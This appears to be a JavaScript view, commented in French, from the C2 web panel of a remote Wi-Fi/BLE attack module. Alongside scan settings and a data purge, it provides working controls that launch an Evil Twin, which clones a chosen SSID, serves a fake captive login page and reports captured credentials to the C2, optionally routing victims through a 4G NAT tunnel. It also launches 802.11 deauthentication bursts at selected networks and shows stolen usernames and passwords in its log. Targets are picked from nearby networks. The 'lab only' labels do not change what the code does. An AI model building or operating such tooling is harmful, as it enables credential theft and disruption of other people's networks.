// Vue Commandes : uniquement les fonctionnalités existantes (scan, état, intervalle,
// pause/reprise, evil twin et deauth lab, STA, purge) + console de suivi modulaire.
import { sendCommand, getAcks, clearData, getNetworks } from "../api.js";
import { on, state } from "../store.js";
import { esc, clock, num, debounce } from "../ui/dom.js";
import { toast } from "../ui/toast.js";
import { openJobConsole, reopenJobConsole, jobConsoleState } from "../ui/jobConsole.js";

export function mount(root, ctx) {
  root.innerHTML = `
    <div class="grid cols-2">
      <div class="card">
        <div class="card-head"><h2>Session de scan</h2></div>
        <div class="card-body stack">
          <div class="row">
            <button class="btn primary" data-cmd="scan">Scanner maintenant</button>
            <button class="btn" data-cmd="status">Demander l'état</button>
          </div>
          <div class="row">
            <input id="cm-interval" type="number" min="0" max="3600" step="30" placeholder="intervalle (s)" style="flex:1">
            <select id="cm-passes" title="Passes Wi-Fi par session">
              <option value="1">1 passe</option>
              <option value="2" selected>2 passes</option>
              <option value="3">3 passes</option>
            </select>
            <select id="cm-ble" title="Durée du scan BLE par session">
              <option value="0">BLE off</option>
              <option value="3000">BLE 3 s</option>
              <option value="5000">BLE 5 s</option>
              <option value="10000" selected>BLE 10 s</option>
              <option value="20000">BLE 20 s</option>
            </select>
            <label class="check pill" for="cm-passive" title="Aucune émission : Wi-Fi et BLE en écoute passive">
              <input type="checkbox" id="cm-passive"> Écoute passive
            </label>
            <button class="btn" data-cmd="config">Appliquer</button>
          </div>
          <div class="row">
            <span class="muted small">Présets :</span>
            <button class="btn sm" data-preset="fixed">Fixe (300 s)</button>
            <button class="btn sm" data-preset="mobile">Mobile continu</button>
            <button class="btn sm" data-preset="stealth">Furtif passif</button>
          </div>
          <p class="muted small">0 = continu, sinon 60 à 3600 s · 1 à 3 passes Wi-Fi · BLE 0 (aucun) ou 3000 à 20000 ms · « Écoute passive » supprime toute émission. Les réglages sont sauvegardés en NVS et relus au démarrage.</p>
        </div>
      </div>
      <div class="card">
        <div class="card-head"><h2>Radio</h2><span class="spacer"></span><span class="badge acc">F15</span></div>
        <div class="card-body stack">
          <div class="row">
            <button class="btn" data-cmd="pause">Pause</button>
            <button class="btn" data-cmd="resume">Reprendre</button>
          </div>
          <p class="muted small">« Pause » garde la radio au repos (scan suspendu) jusqu'à « Reprendre ». Tout travail en cours est arrêté par « Reprendre ».</p>
        </div>
      </div>
    </div>

    <div class="card">
      <div class="card-head">
        <h2>Evil Twin</h2><span class="spacer"></span><span class="badge warn">lab</span>
      </div>
      <div class="card-body stack">
        <div class="row">
          <select id="cm-evil-pick" title="SSID vus lors des derniers scans" style="min-width:120px"></select>
          <input id="cm-evil" placeholder="SSID à cloner (liste ou saisie libre)" style="flex:1;min-width:200px">
          <select id="cm-evil-dur" title="Durée">
            <option value="120">2 min</option>
            <option value="300">5 min</option>
            <option value="600" selected>10 min</option>
            <option value="1800">30 min</option>
          </select>
          <label class="check pill" for="cm-evil-nat" title="Active le NAPT lwIP : les clients du SoftAP sortent par la 4G (lab)">
            <input type="checkbox" id="cm-evil-nat"> Tunnel NAT 4G (lab)
          </label>
          <button class="btn danger" id="cm-evil-run">Lancer l'Evil Twin</button>
        </div>
        <p class="muted small">Crée un réseau ouvert au nom du SSID ciblé, sert une page de connexion factice et remonte les identifiants au C2. Avec « Tunnel NAT 4G », le SoftAP devient une passerelle vers la 4G (NAPT lwIP, DNS amont annoncé par DHCP) et la page reste joignable sur 192.168.4.1 ; le travail ne s'arrête alors qu'à la durée demandée. Usage laboratoire / matériel autorisé uniquement.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head"><h2>Deauth</h2><span class="spacer"></span><span class="badge warn">lab</span></div>
      <div class="card-body stack">
        <div class="row">
          <select id="cm-bssid-pick" title="Réseaux vus lors des derniers scans" style="min-width:130px"></select>
          <input id="cm-bssid" placeholder="BSSID cible (aa:bb:cc:dd:ee:ff)" style="flex:1;min-width:200px">
          <input id="cm-ch" type="number" min="1" max="196" placeholder="canal" style="width:110px">
          <input id="cm-sta" placeholder="client (optionnel)" style="width:170px">
          <select id="cm-deauth-dur" title="Durée">
            <option value="10">10 s</option>
            <option value="15" selected>15 s</option>
            <option value="30">30 s</option>
            <option value="60">60 s</option>
          </select>
          <button class="btn danger" id="cm-deauth-run">Lancer le Deauth</button>
        </div>
        <p class="muted small">Rafales de désauthentification 802.11 vers le BSSID ciblé, sur son canal. Le scan est suspendu pendant le travail. Usage laboratoire / matériel autorisé uniquement.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head"><h2>Connexion STA</h2></div>
      <div class="card-body stack">
        <div class="row">
          <select id="cm-ssid-pick" title="SSID vus lors des derniers scans" style="min-width:110px"></select>
          <input id="cm-ssid" placeholder="SSID à joindre" style="flex:1;min-width:160px">
          <input id="cm-pass" type="password" placeholder="mot de passe (vide = ouvert)" style="flex:1;min-width:160px">
          <button class="btn" data-cmd="sta">Rejoindre</button>
        </div>
        <p class="muted small">Suspend le scan le temps d'obtenir une IP, puis rend la main.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head">
        <h2>Données collectées</h2><span class="spacer"></span><span class="badge bad">destructif</span>
      </div>
      <div class="card-body stack">
        <div class="row">
          <span class="muted">Actuellement :</span>
          <span class="mono" id="cm-counts">—</span>
        </div>
        <div class="row">
          <label class="sr-only" for="cm-scope">Périmètre</label>
          <select id="cm-scope">
            <option value="captures">Captures (réseaux, observations, sessions)</option>
            <option value="commands">Journal des commandes</option>
            <option value="all">Tout effacer</option>
          </select>
          <input id="cm-confirm" type="text" placeholder="Tapez EFFACER pour confirmer" autocomplete="off" style="flex:1;min-width:220px">
          <button class="btn danger" id="cm-clear" disabled>Purger</button>
        </div>
        <p class="muted small">Suppression définitive en base SQLite. Les modules ne sont pas supprimés.</p>
      </div>
    </div>

    <div class="card">
      <div class="card-head"><h2>Journal des commandes</h2><span class="spacer"></span><span class="muted" id="cm-count"></span></div>
      <div class="card-body tight"><ul id="cm-log"></ul></div>
    </div>`;

  const pending = new Map(); // rid -> li
  const seen = new Set();
  let lastN = 0;
  let recent = [];          // réseaux Wi-Fi vus récemment (pour les sélecteurs)

  // Présets de session : intervalles et durées mesurés (F8, F9, F10).
  const PRESETS = {
    fixed:   { interval: 300, wifi_passes: 2, ble_ms: 10000, passive_only: false },
    mobile:  { interval: 0, wifi_passes: 1, ble_ms: 5000, passive_only: false },
    stealth: { interval: 600, wifi_passes: 2, ble_ms: 5000, passive_only: true },
  };

  function setBle(ms) {
    const sel = root.querySelector("#cm-ble");
    const v = Number(ms);
    if (![...sel.options].some((o) => Number(o.value) === v)) {
      sel.insertAdjacentHTML("beforeend", `<option value="${v}">BLE ${v / 1000} s</option>`);
    }
    sel.value = String(v);
  }

  // Réglages actuellement affichés (intervalle vide = inchangé).
  function readCfg() {
    const s = root.querySelector("#cm-interval").value.trim();
    return {
      ...(s === "" ? {} : { s: Number(s) }),
      wifi_passes: Number(root.querySelector("#cm-passes").value),
      ble_ms: Number(root.querySelector("#cm-ble").value),
      passive_only: root.querySelector("#cm-passive").checked,
    };
  }

  // Recopie l'état connu du module (champ "config" d'app_status_json) dans le formulaire.
  function fillCfg(st) {
    if (!st) return;
    const iv = root.querySelector("#cm-interval");
    if (st.interval != null && iv.value === "") iv.value = String(st.interval);
    if (st.wifi_passes != null) root.querySelector("#cm-passes").value = String(st.wifi_passes);
    if (st.ble_ms != null) setBle(st.ble_ms);
    if (st.passive_only != null) root.querySelector("#cm-passive").checked = !!st.passive_only;
  }

  fillCfg((state.summary?.devices || []).find((d) => d.id === state.deviceId)?.state);

  // Tant que l'utilisateur n'a rien modifié, le formulaire suit l'état connu du module.
  let cfgTouched = false;
  root.querySelectorAll("#cm-interval, #cm-passes, #cm-ble, #cm-passive")
    .forEach((el) => el.addEventListener("change", () => { cfgTouched = true; }));
  const cfgState = (id) => (state.summary?.devices || []).find((d) => d.id === id)?.state;

  function fillSelect(id, entries, placeholder) {
    const sel = document.getElementById(id);
    if (!sel) return;
    const cur = sel.value;
    sel.innerHTML = `<option value="">${esc(placeholder)}</option>` +
      entries.map(([v, label]) => `<option value="${esc(v)}">${esc(label)}</option>`).join("");
    if ([...sel.options].some((o) => o.value === cur)) sel.value = cur;
  }

  async function loadRecent() {
    try {
      const nets = await getNetworks({ type: "WIFI", limit: 200, sort: "last" });
      const seenMac = new Set();
      recent = nets.filter((n) => (seenMac.has(n.mac) ? false : (seenMac.add(n.mac), true)));
      const ssids = [...new Set(recent.map((n) => n.ssid).filter(Boolean))].slice(0, 80);
      fillSelect("cm-evil-pick", ssids.map((v) => [v, v]), "— SSID récents —");
      fillSelect("cm-ssid-pick", ssids.map((v) => [v, v]), "— SSID récents —");
      fillSelect("cm-bssid-pick",
        recent.filter((n) => n.channel)
          .map((n) => [n.mac, `${n.ssid || "(sans nom)"} — ${n.mac} (canal ${n.channel})`]),
        "— réseaux récents —");
    } catch { /* serveur indisponible */ }
  }

  document.getElementById("cm-evil-pick").addEventListener("change", (e) => {
    if (e.target.value) document.getElementById("cm-evil").value = e.target.value;
  });
  document.getElementById("cm-ssid-pick").addEventListener("change", (e) => {
    if (e.target.value) document.getElementById("cm-ssid").value = e.target.value;
  });
  document.getElementById("cm-bssid-pick").addEventListener("change", (e) => {
    const n = recent.find((x) => x.mac === e.target.value);
    if (n) {
      document.getElementById("cm-bssid").value = n.mac;
      if (n.channel) document.getElementById("cm-ch").value = n.channel;
    }
  });

  /* ----------------------------- journal ----------------------------- */
  function logLine(kind, text, sub = "") {
    const li = document.createElement("li");
    li.className = `log-line ${kind}`;
    li.innerHTML = `<span class="ic">${kind === "ok" ? "✔" : kind === "bad" ? "✘" : "…"}</span>
      <span class="txt">${esc(text)}</span>
      ${sub ? `<span class="sub">${esc(sub)}</span>` : ""}`;
    return li;
  }

  function ackSummary(p) {
    if (p.cmd === "capture") return `capture ${p.ssid} : ${p.user} / ${p.pass}`;
    if (p.cmd === "job") return `travail ${p.job} ${p.ok === false ? "en erreur : " + (p.err || "?") : "terminé"}`;
    if (p.cmd === "config") {
      const iv = p.interval == null ? "?" : p.interval === 0 ? "continu" : `${p.interval} s`;
      return `config : ${iv} · ${p.wifi_passes ?? "?"} passe(s) · BLE ${p.ble_ms ? `${p.ble_ms} ms` : "off"}` +
        `${p.passive_only ? " · passif" : ""}`;
    }
    return `${p.cmd || "?"}${p.s != null ? " = " + p.s : ""}${p.err ? " — " + p.err : ""}`;
  }

  function renderAck(a) {
    const p = a.payload || {};
    const ok = p.ok !== false && !p.err;
    if (a.n != null) {
      if (seen.has(a.n)) return;
      seen.add(a.n);
      lastN = Math.max(lastN, a.n);
    }
    if (p.cmd === "capture") {
      toast({ title: "Identifiants capturés", sub: `${p.ssid} — ${p.user}`, kind: "bad", ttl: 9000 });
      document.getElementById("cm-log").prepend(logLine("bad", ackSummary(p), `${a.device} · ${clock(a.received_at)}`));
      return;
    }
    // Solde la ligne « en attente » correspondant à cet acquittement.
    if (a.rid != null) {
      const li = pending.get(a.rid);
      if (li) {
        if (p.state === "pending") {
          // Travail long : on affiche « en cours » et on neutralise le timeout 30 s.
          li.dataset.long = "1";
          li.className = "log-line wait";
          li.querySelector(".ic").textContent = "…";
          li.querySelector(".sub").textContent = "en cours";
        } else {
          li.className = `log-line ${ok ? "ok" : "bad"}`;
          li.querySelector(".ic").textContent = ok ? "✔" : "✘";
          li.querySelector(".sub").textContent = `${a.device} · ${ok ? "ok" : "erreur"}`;
          pending.delete(a.rid);
        }
      }
    }
    if (p.cmd === "job") {
      for (const [rid, li] of pending) {
        if (li.dataset.cmd === p.job) {
          li.className = `log-line ${ok ? "ok" : "bad"}`;
          li.querySelector(".ic").textContent = ok ? "✔" : "✘";
          li.querySelector(".sub").textContent = `${a.device} · terminé`;
          pending.delete(rid);
          break;
        }
      }
    }
    if (p.cmd === "config" && ok) {
      fillCfg(p);                                       // valeurs réellement retenues
    }
    toast({ title: ok ? "Acquittement reçu" : "Commande en erreur", sub: `${a.device} — ${ackSummary(p)}`, kind: ok ? "ok" : "bad", ttl: 4000 });
  }

  async function send(cmd, extra = {}) {
    if (!state.deviceId) {
      toast({ title: "Aucun module", sub: "Sélectionnez un module.", kind: "warn" });
      return null;
    }
    const li = logLine("wait", `${cmd} → ${state.deviceId}`, "en attente");
    li.dataset.cmd = cmd;
    document.getElementById("cm-log").prepend(li);
    try {
      const { rid } = await sendCommand(state.deviceId, cmd, extra);
      li.querySelector(".txt").textContent = `${cmd} → ${state.deviceId} (rid ${rid})`;
      pending.set(rid, li);
      setTimeout(() => {
        if (pending.get(rid) === li && !li.dataset.long) {
          pending.delete(rid);
          li.className = "log-line bad";
          li.querySelector(".ic").textContent = "✘";
          li.querySelector(".sub").textContent = "pas d'acquittement (30 s)";
        }
      }, 30000);
      return rid;
    } catch (e) {
      li.className = "log-line bad";
      li.querySelector(".ic").textContent = "✘";
      li.querySelector(".sub").textContent = e.message;
      return null;
    }
  }

  /* ----------------------------- actions ----------------------------- */
  root.querySelectorAll("[data-cmd]").forEach((b) => b.addEventListener("click", () => {
    const cmd = b.dataset.cmd;
    if (cmd === "config") {
      send("config", readCfg());
    } else if (cmd === "interval") {
      const v = root.querySelector("#cm-interval").value;
      if (v === "") return toast({ title: "Intervalle manquant", kind: "warn" });
      send("interval", { s: Number(v) });
    } else if (cmd === "sta") {
      const ssid = root.querySelector("#cm-ssid").value.trim();
      const pass = root.querySelector("#cm-pass").value;
      if (!ssid) return toast({ title: "SSID manquant", kind: "warn" });
      send("sta", { ssid, pass });
    } else {
      send(cmd);
    }
  }));

  // Présets : remplissent le formulaire puis appliquent (une seule commande "config").
  root.querySelectorAll("[data-preset]").forEach((b) => b.addEventListener("click", () => {
    const p = PRESETS[b.dataset.preset];
    if (!p) return;
    root.querySelector("#cm-interval").value = String(p.interval);
    root.querySelector("#cm-passes").value = String(p.wifi_passes);
    setBle(p.ble_ms);
    root.querySelector("#cm-passive").checked = p.passive_only;
    send("config", { s: p.interval, wifi_passes: p.wifi_passes, ble_ms: p.ble_ms, passive_only: p.passive_only });
  }));

  const evilBtn = root.querySelector("#cm-evil-run");
  function syncEvilButton() {
    const st = jobConsoleState();
    if (st.exists && !st.ended && st.job === "evil") {
      evilBtn.textContent = "Ouvrir le suivi";
      evilBtn.classList.remove("danger");
      evilBtn.classList.add("primary");
      evilBtn.title = `${st.title} — en cours`;
    } else {
      evilBtn.textContent = "Lancer l'Evil Twin";
      evilBtn.classList.add("danger");
      evilBtn.classList.remove("primary");
      evilBtn.title = "Lab uniquement";
    }
    // Le travail est fini : solder la ligne « evil » du journal même si l'ack a été manqué par le flux.
    if (st.exists && st.ended) {
      for (const [rid, li] of pending) {
        if (li.dataset.cmd === st.job) {
          li.className = `log-line ${st.state === "ok" ? "ok" : "bad"}`;
          li.querySelector(".ic").textContent = st.state === "ok" ? "✔" : "✘";
          li.querySelector(".sub").textContent = "terminé";
          pending.delete(rid);
          break;
        }
      }
    }
  }
  evilBtn.addEventListener("click", async () => {
    const st = jobConsoleState();
    if (st.exists && !st.ended && st.job === "evil") {  // suivi Evil Twin en cours : on l'ouvre, pas de relance
      reopenJobConsole();
      return;
    }
    const ssid = root.querySelector("#cm-evil").value.trim();
    const dur = Number(root.querySelector("#cm-evil-dur").value);
    const nat = root.querySelector("#cm-evil-nat").checked;
    if (!ssid) return toast({ title: "SSID cible manquant", kind: "warn" });
    const what = nat ? `l'Evil Twin + tunnel NAT 4G sur « ${ssid} »` : `l'Evil Twin sur « ${ssid} »`;
    if (!confirm(`Lancer ${what} ? (lab uniquement)`)) return;
    const rid = await send("evil", { ssid, dur, nat });
    if (rid == null) return;
    openJobConsole({
      job: "evil",
      title: `Evil Twin — ${ssid}`,
      subtitle: nat ? "Portail captif + tunnel NAT 4G · usage laboratoire" : "Portail captif · usage laboratoire",
      device: state.deviceId,
      rid,
      fields: [
        ["SSID cible", ssid],
        ["Durée", `${dur} s`],
        ["Tunnel NAT 4G", nat ? "actif" : "non"],
        ["Module", state.deviceId],
      ],
    });
    syncEvilButton();
  });

  root.querySelector("#cm-deauth-run").addEventListener("click", async () => {
    const bssid = root.querySelector("#cm-bssid").value.trim();
    const ch = Number(root.querySelector("#cm-ch").value);
    const dur = Number(root.querySelector("#cm-deauth-dur").value);
    if (!/^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$/.test(bssid)) return toast({ title: "BSSID invalide", kind: "warn" });
    if (!ch || ch < 1 || ch > 196) return toast({ title: "Canal requis (1–196)", kind: "warn" });
    if (!confirm(`Lancer un deauth sur ${bssid} (canal ${ch}) ? (lab uniquement)`)) return;
    const sta = root.querySelector("#cm-sta").value.trim();
    if (sta && !/^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$/.test(sta)) return toast({ title: "MAC client invalide", kind: "warn" });
    const extra = { bssid, ch, dur };
    if (sta) extra.sta = sta;
    const rid = await send("deauth", extra);
    if (rid == null) return;
    openJobConsole({
      job: "deauth",
      title: `Deauth — ${bssid}`,
      subtitle: "Désauthentification 802.11 · usage laboratoire",
      device: state.deviceId,
      rid,
      fields: [["BSSID", bssid], ["Canal", String(ch)], ["Durée", `${dur} s`], ["Module", state.deviceId]],
    });
  });

  /* ------------------------------ purge ------------------------------ */
  function renderCounts() {
    const c = state.summary?.counts;
    document.getElementById("cm-counts").textContent = c
      ? `${num(c.wifi)} Wi-Fi · ${num(c.ble)} BLE · ${num(c.sessions)} sessions · ${num(c.obs)} observations`
      : "—";
  }

  const confirmInput = document.getElementById("cm-confirm");
  const clearBtn = document.getElementById("cm-clear");
  confirmInput.addEventListener("input", () => {
    clearBtn.disabled = confirmInput.value.trim().toUpperCase() !== "EFFACER";
  });
  clearBtn.addEventListener("click", async () => {
    const scope = document.getElementById("cm-scope").value;
    if (confirmInput.value.trim().toUpperCase() !== "EFFACER") return;
    clearBtn.disabled = true;
    clearBtn.textContent = "Purge…";
    try {
      const res = await clearData(scope, "EFFACER");
      const total = Object.values(res.deleted || {}).reduce((a, b) => a + b, 0);
      toast({ title: "Données purgées", sub: `${num(total)} ligne(s) supprimée(s)`, kind: "ok" });
      lastN = 0; seen.clear();
      if (scope !== "captures") loadHistory();
      confirmInput.value = "";
      ctx.refresh?.();
    } catch (e) {
      toast({ title: "Purge refusée", sub: e.message, kind: "bad" });
    } finally {
      clearBtn.textContent = "Purger";
      clearBtn.disabled = confirmInput.value.trim().toUpperCase() !== "EFFACER";
    }
  });

  /* ---------------------------- historique ---------------------------- */
  async function loadHistory() {
    try {
      const acks = await getAcks(0);
      const list = acks.slice(0, 60).reverse();
      const host = document.getElementById("cm-log");
      host.innerHTML = "";
      for (const a of list) {
        seen.add(a.n);
        lastN = Math.max(lastN, a.n);
        const p = a.payload || {};
        const ok = p.ok !== false && !p.err;
        host.prepend(logLine(ok ? "ok" : "bad", ackSummary(p), `${a.device} · ${clock(a.received_at)}`));
      }
      document.getElementById("cm-count").textContent = `${acks.length} réponses`;
    } catch { /* serveur indisponible */ }
  }

  const offAck = on("ack", renderAck);
  const offSum = on("summary", renderCounts);
  const offSumCfg = on("summary", () => { if (!cfgTouched) fillCfg(cfgState(state.deviceId)); });
  const offJob = on("jobconsole", syncEvilButton);
  const reloadRecent = debounce(loadRecent, 600);
  const offNet = on("net", reloadRecent);
  const offSess = on("session", reloadRecent);
  loadRecent();
  syncEvilButton();
  renderCounts();
  loadHistory();

  const poll = setInterval(async () => {
    if (state.stream === "open") return;
    try {
      const acks = await getAcks(lastN);
      for (const a of acks.slice().reverse()) renderAck(a);
    } catch { /* ignore */ }
  }, 6000);

  return { destroy() { offAck(); offSum(); offSumCfg(); offJob(); offNet(); offSess(); clearInterval(poll); }, refresh: loadHistory };
}
